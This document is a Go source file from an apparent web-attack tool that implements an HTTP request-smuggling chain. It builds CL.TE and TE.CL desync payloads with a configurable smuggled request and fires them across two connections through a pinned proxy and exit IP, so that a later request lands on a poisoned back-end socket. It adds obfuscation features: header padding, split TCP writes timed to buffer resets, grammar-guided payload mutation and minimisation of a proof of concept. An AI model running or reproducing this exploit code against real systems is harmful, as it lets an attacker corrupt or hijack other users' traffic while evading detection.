package probe

import (
	"bytes"
	"context"
	"fmt"
	"net"
	"sort"
	"strconv"
	"strings"
	"time"

	rawhttp "github.com/projectdiscovery/rawhttp/client"
	"github.com/skyrimdlyalohov-droid/omnislash/obfuscation"
)

// SmuggleChainProbe verifies a CL.TE desync across connections. It plants the
// "0\r\n\r\nG" prefix with one request and then sends a normal victim request
// on a second connection. A front-end that closes each client connection but
// reuses its back-end socket delivers the desynced response to the victim, and
// the victim request line arrives at the back-end prefixed with "G"
// ("GPOST ...").
//
// The probe never dials. Runner supplies a ConnSource bound to one pinned
// session, so both connections share one proxy and one exit IP.
type SmuggleChainProbe struct {
	// Variant selects the framing disagreement. CL.TE is the original "GPOST"
	// chain; TE.CL plants a complete second request inside a chunked body.
	Variant SmuggleVariant

	// CarrierMethod is the method of the connection-planting request. Empty
	// keeps the historical POST; full-auto sets GET for a read-only carrier.
	CarrierMethod string

	// VictimMethod defaults to POST: with the CL.TE prefix the back-end sees
	// "G"+method, so POST becomes the GPOST marker.
	VictimMethod string
	VictimPath   string
	// VictimHeaders are added to the victim request verbatim.
	VictimHeaders []rawhttp.Header

	// Fields of the request smuggled inside a TE.CL chunk. SmuggledMethod and
	// SmuggledPath default to GET and "/omnislash-<nonce>"; SmuggledHost
	// defaults to the target's Host. SmuggledBody is emitted verbatim.
	SmuggledMethod string
	SmuggledPath   string
	SmuggledHost   string
	SmuggledBody   string

	// SuccessContains is the marker a desynced response must contain. The probe
	// does not guess: without a marker it reports evidence and no verdict.
	SuccessContains string

	// Attempts is how many times the two-request chain is tried. A back-end
	// connection pool may need several tries before the victim lands on the
	// poisoned socket. Default 3.
	Attempts int

	Timeout   time.Duration
	Idle      time.Duration
	MaxHeader int64
	MaxBody   int64

	// The following three knobs enable the physical-syntax synthesizer. They
	// are opt-in: leaving them at zero keeps the historical byte-exact chain.
	// EntropyOracle measures one X-Pad hypothesis. When set, ExecuteMulti
	// calibrates B_cap with RingBufferBisector before building the payload and
	// records the alignment target. The probe never dials on its own here: the
	// caller owns the oracle and therefore the traffic policy.
	EntropyOracle obfuscation.BufferOracle
	// AlignPrefix pads the carrier header block to PrefixTargetLength(B_cap).
	// It requires EntropyOracle and is a no-op if the page is already too long.
	AlignPrefix bool

	// SplitWrites emits the carrier payload as two pivot-aligned records with
	// TCP_NODELAY. DesyncPivot overrides the detected boundary; zero detects
	// it from the CL/TE framing. BufferPhaseOmega supplies the reset frequency
	// until a Koopman fit becomes available.
	SplitWrites      bool
	DesyncPivot      int
	BufferPhaseOmega float64

	// GrammarVerdict enables the CEGIS loop: statuses 400/501 exclude a grammar
	// class. MPSPairWeights couples the surviving classes ("ruleA|ruleB").
	// GrammarSignal enables the ddmin handoff on a positive W2²/TDA/MDL signal.
	GrammarVerdict obfuscation.GrammarOracle
	MPSPairWeights map[string]float64
	GrammarSignal  obfuscation.GrammarSignalOracle
}

func (p *SmuggleChainProbe) Name() string { return "smuggling/cl.te-chain" }

// carrierMethod preserves the historical POST default while allowing the
// full-auto pipeline to plant the prefix with a GET.
func (p *SmuggleChainProbe) carrierMethod() string {
	if m := strings.TrimSpace(p.CarrierMethod); m != "" {
		return m
	}
	return "POST"
}

// Execute cannot run the chain: the technique needs a second connection by
// definition. Runner detects MultiConnProbe and calls ExecuteMulti.
func (p *SmuggleChainProbe) Execute(ctx context.Context, target Target, conn net.Conn) (*Result, error) {
	return nil, fmt.Errorf("%w: use ExecuteMulti", ErrMultiConn)
}

// ExecuteMulti plants the prefix, then sends the victim on a fresh connection.
// Each attempt closes both sockets; the poisoned state lives in the front-end's
// back-end pool, which is exactly what the probe is testing.
func (p *SmuggleChainProbe) ExecuteMulti(ctx context.Context, target Target, source ConnSource) (*Result, error) {
	if target.Addr == "" {
		return nil, fmt.Errorf("probe: target address is required")
	}
	attempts := p.Attempts
	if attempts <= 0 {
		attempts = 3
	}

	variant := p.Variant
	if variant == "" {
		variant = VariantCLTE
	}
	var payload []byte
	var err error
	if variant == VariantTECL {
		payload, err = p.buildTECL(target)
	} else {
		payload, err = (&SmugglingProbe{Variant: variant, Method: p.carrierMethod()}).build(variant, target, "/")
	}
	if err != nil {
		return nil, err
	}
	victim, err := p.renderVictim(target)
	if err != nil {
		return nil, err
	}

	// Phase 1: calibrate the upstream page with the injected latency oracle.
	// Wasserstein2Decompose supplies ShapeSq, the memory-buffering/streaming
	// detector; the bisector never opens a socket itself.
	var calibrationDetail string
	if p.EntropyOracle != nil {
		bisector := &obfuscation.RingBufferBisector{
			Oracle: p.EntropyOracle,
			Shape: func(clean, padded []float64) float64 {
				return Wasserstein2Decompose(clean, padded).ShapeSq
			},
		}
		capBytes, err := bisector.Calibrate()
		if err != nil {
			return nil, fmt.Errorf("probe: buffer calibration: %w", err)
		}
		targetLen := obfuscation.PrefixTargetLength(capBytes)
		calibrationDetail = fmt.Sprintf("B_cap=%d prefix_target=%d", capBytes, targetLen)
		if p.AlignPrefix {
			payload = alignPrefixToBuffer(payload, capBytes)
		}
	}

	// Phase 3: counterexample-guided byte chimeras. A minimized poc replaces
	// the carrier only after a positive confirmation signal.
	var grammarDetail string
	if p.GrammarVerdict != nil || len(p.MPSPairWeights) > 0 {
		synthesis, err := (&obfuscation.GrammarCEGISSynthesizer{
			Base:        payload,
			PairWeights: p.MPSPairWeights,
			Verdict:     p.GrammarVerdict,
			Signal:      p.GrammarSignal,
		}).Synthesize()
		if err != nil {
			return nil, fmt.Errorf("probe: grammar synthesis: %w", err)
		}
		candidate := synthesis.Payload
		if len(synthesis.Minimized) > 0 {
			candidate = synthesis.Minimized
		}
		if len(candidate) > 0 {
			payload = candidate
		}
		grammarDetail = fmt.Sprintf("rules=%v rejected=%v signal=%+v minimized=%t",
			synthesis.Rules, synthesis.Rejected, synthesis.Signal, len(synthesis.Minimized) > 0)
	}

	var splitDetail string
	if p.SplitWrites {
		pivot := p.DesyncPivot
		if pivot <= 0 {
			pivot = defaultDesyncPivot(payload, variant)
		}
		if pivot <= 0 || pivot >= len(payload) {
			return nil, fmt.Errorf("probe: desync pivot %d outside payload of %d bytes", pivot, len(payload))
		}
		splitDetail = fmt.Sprintf("pivot=%d omega=%.1frad/s", pivot, p.BufferPhaseOmega)
	}

	conn, err := source.Dial(ctx)
	if err != nil {
		return nil, fmt.Errorf("probe: dial for payload: %w", err)
	}
	e := newExec(ctx, p.Name(), target, conn, p.Timeout, p.MaxHeader, p.MaxBody)
	// conn is reassigned between the payload and victim stages; a failed dial
	// leaves it nil. Guard the deferred close so the real dial error is returned
	// instead of a nil-pointer panic being recorded as precision loss.
	defer func() {
		if conn != nil {
			_ = conn.Close()
		}
	}()
	if calibrationDetail != "" {
		addFindingOnce(e.res, Finding{Kind: "buffer_cap_calibrated", Confidence: ConfidenceLow, Detail: calibrationDetail})
	}
	if grammarDetail != "" {
		addFindingOnce(e.res, Finding{Kind: "grammar_cegis_candidate", Confidence: ConfidenceLow, Detail: grammarDetail})
	}
	if splitDetail != "" {
		addFindingOnce(e.res, Finding{Kind: "split_record_write", Confidence: ConfidenceLow, Detail: splitDetail})
	}
	idle := orDuration(p.Idle, 2*time.Second)
	// Payload-response latencies are the delay-embedding samples used to lock
	// the second chunk to the anti-phase of the backend buffer reset.
	phaseSamples := make([]float64, 0, attempts)

	for attempt := 1; attempt <= attempts; attempt++ {
		if err := ctx.Err(); err != nil {
			return e.finish(), err
		}
		if attempt > 1 {
			// The previous attempt ended on the victim socket. A new attempt
			// must plant its prefix on a fresh client connection; writing the
			// payload into the victim stream would test nothing and would
			// corrupt any buffered response.
			_ = conn.Close()
			conn, err = source.Dial(ctx)
			if err != nil {
				return e.finish(), fmt.Errorf("probe: dial for payload (attempt %d): %w", attempt, err)
			}
			e.attach(conn)
		}
		var writeErr error
		if p.SplitWrites {
			pivot := p.DesyncPivot
			if pivot <= 0 {
				pivot = defaultDesyncPivot(payload, variant)
			}
			omega := p.BufferPhaseOmega
			if omega == 0 && len(phaseSamples) >= 4 {
				if fit, ok := FitBufferPhase(phaseSamples, idle); ok {
					omega = fit.DominantOmega
				}
			}
			writeErr = e.writeSplit(payload, obfuscation.NewSplitRecordWriter(pivot, omega))
		} else {
			writeErr = e.write(payload)
		}
		if writeErr != nil {
			return e.finish(), fmt.Errorf("probe: payload write (attempt %d): %w", attempt, writeErr)
		}
		probeResp, readErr := e.read()
		if readErr != nil && !isTimeout(readErr) && probeResp == nil {
			return e.finish(), fmt.Errorf("probe: payload read (attempt %d): %w", attempt, readErr)
		}
		if probeResp != nil && len(e.res.Exchanges) > 0 {
			lastWrite := e.res.Exchanges[len(e.res.Exchanges)-1].At
			if latency := probeResp.At - lastWrite; latency > 0 {
				phaseSamples = append(phaseSamples, float64(latency.Microseconds())/1000.0)
			}
		}

		// The desync is carried by the front-end's back-end connection, so the
		// victim goes to a new client connection. Close the first socket first:
		// keeping it open would only tie up a slot the front-end already closed.
		_ = conn.Close()
		conn, err = source.Dial(ctx)
		if err != nil {
			return e.finish(), fmt.Errorf("probe: dial for victim (attempt %d): %w", attempt, err)
		}
		e.attach(conn)

		if len(phaseSamples) >= 4 {
			if fit, ok := FitBufferPhase(phaseSamples, idle); ok {
				wait := fit.AntiPhaseOffset()
				if wait > 10*time.Millisecond {
					wait = 10 * time.Millisecond
				}
				if wait > 0 {
					addFindingOnce(e.res, Finding{Kind: "koopman_chain_phase", Confidence: ConfidenceLow,
						Detail: fmt.Sprintf("attempt=%d omega=%.1frad/s sigma=%.1f/s anti_phase=%s",
							attempt, fit.DominantOmega, fit.DominantSigma, wait)})
					if err := sleepContext(ctx, wait); err != nil {
						return e.finish(), err
					}
				}
			}
		}

		if err := e.write(victim); err != nil {
			return e.finish(), fmt.Errorf("probe: victim write (attempt %d): %w", attempt, err)
		}
		after := e.readUntilIdle(idle)

		if p.SuccessContains != "" {
			// TE.CL often returns the smuggled response to the poison request
			// itself; CL.TE delivers it to the victim socket. Check both.
			for _, r := range append([]*Response{probeResp}, after...) {
				if r != nil && p.markerIn(r) {
					e.addFinding(Finding{
						Kind:       "smuggle_confirmed",
						Confidence: ConfidenceHigh,
						Detail:     fmt.Sprintf("response %d contained %q after a %s chain", r.Seq, p.SuccessContains, variant),
						Response:   r.Seq,
					})
					minimal := obfuscation.MinimizeASTPayload(obfuscation.ParseRequestAST(payload),
						func(candidate obfuscation.RequestAST) bool { return obfuscation.HasFramingConflict(candidate) })
					addFindingOnce(e.res, Finding{Kind: "ast_minimized_poc", Confidence: ConfidenceLow,
						Detail: fmt.Sprintf("framing-conflict PoC after ddmin: %q", minimal.Render())})
					return e.finish(), nil
				}
			}
		}
	}

	e.addFinding(Finding{
		Kind:       "smuggle_chain_unconfirmed",
		Confidence: ConfidenceLow,
		Detail:     fmt.Sprintf("marker %q did not appear after %d attempts", p.SuccessContains, attempts),
	})
	return e.finish(), nil
}

// buildTECL builds the mirror chain. The front-end honours Transfer-Encoding
// and forwards the whole chunked body. A Content-Length back-end reads only the
// chunk-size line ("87\r\n"), then parses the chunk data as its next request.
// The smuggled request is deliberately short of body bytes so the following
// victim request supplies the rest, as in the classic TE.CL exploit.
func (p *SmuggleChainProbe) buildTECL(target Target) ([]byte, error) {
	method := p.SmuggledMethod
	if method == "" {
		method = "GET"
	}
	path := p.SmuggledPath
	if path == "" {
		path = "/omnislash-" + newNonce()
	}
	host := p.SmuggledHost
	if host == "" {
		host = target.HostHeader()
	}
	body := p.SmuggledBody
	if body == "" {
		body = "x=1"
	}
	smuggled, err := render(requestSpec{
		Method: method,
		Path:   path,
		Headers: []rawhttp.Header{
			{Key: "Host", Value: host},
			{Key: "Content-Type", Value: "application/x-www-form-urlencoded"},
			{Key: "Content-Length", Value: strconv.Itoa(len(body) + 12)},
		},
		Body: []byte(body),
	})
	if err != nil {
		return nil, fmt.Errorf("probe: render smuggled request: %w", err)
	}
	chunk := strconv.FormatInt(int64(len(smuggled)), 16) + "\r\n" + string(smuggled) + "\r\n0\r\n\r\n"
	outer, err := render(requestSpec{
		Method: p.carrierMethod(),
		Path:   target.RequestPath(),
		Headers: []rawhttp.Header{
			{Key: "Host", Value: target.HostHeader()},
			{Key: "User-Agent", Value: "omnislash-probe/1"},
			{Key: "Content-Length", Value: "4"},
			{Key: "Transfer-Encoding", Value: "chunked"},
		},
		Body: []byte(chunk),
	})
	if err != nil {
		return nil, fmt.Errorf("probe: render TE.CL payload: %w", err)
	}
	return outer, nil
}

func (p *SmuggleChainProbe) renderVictim(target Target) ([]byte, error) {
	method := p.VictimMethod
	if method == "" {
		method = "POST"
	}
	path := p.VictimPath
	if path == "" {
		path = target.RequestPath()
	}
	headers := []rawhttp.Header{
		{Key: "Host", Value: target.HostHeader()},
		{Key: "User-Agent", Value: "omnislash-probe/1"},
		{Key: "Content-Length", Value: "0"},
		{Key: "Connection", Value: "keep-alive"},
	}
	headers = append(headers, p.stubbornVictimHeaders()...)
	return render(requestSpec{Method: method, Path: path, Headers: headers})
}

func (p *SmuggleChainProbe) markerIn(r *Response) bool {
	if r == nil {
		return false
	}
	if strings.Contains(r.Body, p.SuccessContains) || strings.Contains(r.Reason, p.SuccessContains) {
		return true
	}
	for _, h := range r.Headers {
		if strings.Contains(h.Value, p.SuccessContains) {
			return true
		}
	}
	return false
}

// StubbornAction is one step of a multi-step request plan. Header steps carry
// the lower-cased header name; pause steps carry their timing bucket. Steps
// marked sensitive by the filter are stubborn: they act as partial-order
// barriers because reordering them changes the parser/buffer state.
type StubbornAction struct {
	Kind  string
	Key   string
	Index int
}

// StubbornSetFilter reduces commuting permutations of a request plan to one
// canonical representative. Independent ordinary headers and idle pauses
// commute, so enumerating their orders wastes proxy budget without testing a
// new state; framing/host/connection steps do not commute.
type StubbornSetFilter struct {
	sensitive map[string]bool
}

func NewStubbornSetFilter(sensitive ...string) *StubbornSetFilter {
	f := &StubbornSetFilter{sensitive: make(map[string]bool, len(sensitive))}
	for _, key := range sensitive {
		f.sensitive[strings.ToLower(key)] = true
	}
	return f
}

func (f *StubbornSetFilter) isStubborn(action StubbornAction) bool {
	if f == nil {
		return false
	}
	return f.sensitive[strings.ToLower(action.Key)]
}

// CanonicalActions sorts every maximal run of commuting actions by key and
// original index, leaving stubborn barriers in place.
func (f *StubbornSetFilter) CanonicalActions(actions []StubbornAction) []StubbornAction {
	out := append([]StubbornAction(nil), actions...)
	for start := 0; start < len(out); {
		if f.isStubborn(out[start]) {
			start++
			continue
		}
		end := start
		for end < len(out) && !f.isStubborn(out[end]) {
			end++
		}
		run := out[start:end]
		sort.SliceStable(run, func(i, j int) bool {
			if run[i].Key != run[j].Key {
				return run[i].Key < run[j].Key
			}
			return run[i].Index < run[j].Index
		})
		copy(out[start:end], run)
		start = end
	}
	return out
}

func (f *StubbornSetFilter) CanonicalKey(actions []StubbornAction) string {
	canonical := f.CanonicalActions(actions)
	parts := make([]string, 0, len(canonical))
	for _, action := range canonical {
		parts = append(parts, action.Kind+":"+action.Key)
	}
	return strings.Join(parts, "|")
}

// ReducePermutations enumerates at most limit plans and keeps one action
// sequence per stubborn equivalence class. limit is capped so the helper can
// never turn into a combinatorial flood.
func (f *StubbornSetFilter) ReducePermutations(actions []StubbornAction, limit int) [][]StubbornAction {
	if len(actions) <= 1 {
		return [][]StubbornAction{append([]StubbornAction(nil), actions...)}
	}
	if limit <= 0 || limit > 720 {
		limit = 720
	}
	ordered := append([]StubbornAction(nil), actions...)
	var generate func(int)
	seen := make(map[string]struct{})
	representatives := make([][]StubbornAction, 0, 8)
	generate = func(index int) {
		if len(representatives) >= limit {
			return
		}
		if index == len(ordered) {
			key := f.CanonicalKey(ordered)
			if _, ok := seen[key]; ok {
				return
			}
			seen[key] = struct{}{}
			representatives = append(representatives, f.CanonicalActions(ordered))
			return
		}
		for i := index; i < len(ordered); i++ {
			ordered[index], ordered[i] = ordered[i], ordered[index]
			generate(index + 1)
			ordered[index], ordered[i] = ordered[i], ordered[index]
		}
	}
	generate(0)
	return representatives
}

// stubbornVictimHeaders applies the stubborn-set reduction to optional victim
// headers. Fixed Host/framing headers stay in their original positions; only
// independent extras are canonicalized, so the wire plan is deterministic and
// equivalent orders are never retried.
func (p *SmuggleChainProbe) stubbornVictimHeaders() []rawhttp.Header {
	if p == nil || len(p.VictimHeaders) == 0 {
		return nil
	}
	filter := NewStubbornSetFilter("host", "content-length", "transfer-encoding", "connection")
	actions := make([]StubbornAction, 0, len(p.VictimHeaders))
	for i, header := range p.VictimHeaders {
		actions = append(actions, StubbornAction{Kind: "header", Key: header.Key, Index: i})
	}
	canonical := filter.CanonicalActions(actions)
	out := make([]rawhttp.Header, 0, len(canonical))
	for _, action := range canonical {
		out = append(out, p.VictimHeaders[action.Index])
	}
	return out
}

// alignPrefixToBuffer inserts an X-Pad header so that the complete header
// block (terminator included) is exactly PrefixTargetLength(capBytes) bytes.
// PadHeader owns the exact byte count; the CRLF before it ends the previous
// header, so no extra CRLF is introduced.
func alignPrefixToBuffer(payload []byte, capBytes int) []byte {
	at := bytes.Index(payload, []byte("\r\n\r\n"))
	if at < 0 {
		return payload
	}
	padLen := obfuscation.PrefixTargetLength(capBytes) - at - len("\r\n\r\n")
	pad, err := obfuscation.PadHeader(padLen)
	if err != nil {
		return payload
	}
	out := make([]byte, 0, len(payload)+padLen)
	out = append(out, payload[:at]...)
	out = append(out, '\r', '\n')
	out = append(out, pad[:len(pad)-len("\r\n")]...)
	out = append(out, payload[at:]...)
	return out
}

// defaultDesyncPivot picks the byte where the two framing views diverge: after
// the chunk-size line for TE.CL, and after the declared CL body for CL.TE.
func defaultDesyncPivot(payload []byte, variant SmuggleVariant) int {
	at := bytes.Index(payload, []byte("\r\n\r\n"))
	if at < 0 {
		return 0
	}
	body := payload[at+len("\r\n\r\n"):]
	if variant == VariantTECL {
		if end := bytes.Index(body, []byte("\r\n")); end >= 0 {
			return at + len("\r\n\r\n") + end + len("\r\n")
		}
		return 0
	}
	if end := bytes.LastIndex(body, []byte("0\r\n\r\n")); end >= 0 {
		return at + len("\r\n\r\n") + end + len("0\r\n\r\n")
	}
	return 0
}

// splitWriteRecorder delegates each split segment to the real socket while
// keeping the probe's byte-exact audit trail: one Exchange per net.Conn.Write.
type splitWriteRecorder struct {
	net.Conn
	e  *exec
	at time.Duration
}

func (c *splitWriteRecorder) Write(p []byte) (int, error) {
	t0 := time.Now()
	n, err := c.Conn.Write(p)
	took := time.Since(t0)
	if n > 0 {
		c.e.seq++
		c.e.res.addWrite(c.e.seq, p[:n], c.at, took)
		c.e.sink.record(p[:n])
	}
	return n, err
}

func (c *splitWriteRecorder) SetNoDelay(noDelay bool) error {
	if conn, ok := c.Conn.(interface{ SetNoDelay(bool) error }); ok {
		return conn.SetNoDelay(noDelay)
	}
	return nil
}

func (e *exec) writeSplit(payload []byte, writer *obfuscation.SplitRecordWriter) error {
	if err := e.ctx.Err(); err != nil {
		return err
	}
	_ = e.conn.SetWriteDeadline(e.deadline())
	return writer.WriteTo(&splitWriteRecorder{Conn: e.conn, e: e, at: time.Since(e.start)}, payload)
}
